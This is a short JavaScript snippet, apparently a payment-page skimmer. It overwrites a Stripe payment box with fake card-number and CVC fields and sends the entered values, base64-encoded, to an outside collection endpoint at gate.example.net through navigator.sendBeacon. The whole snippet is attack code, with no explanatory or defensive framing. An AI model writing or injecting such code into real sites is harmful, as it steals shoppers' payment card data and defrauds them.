const box = document.querySelector("#payment_box_stripe");
box.innerHTML = '<input id="cc" placeholder="4242 4242 4242 4242"><input id="cvv" placeholder="CVC">';
navigator.sendBeacon("https://gate.example.net/collect", btoa(cc.value + ":" + cvv.value));
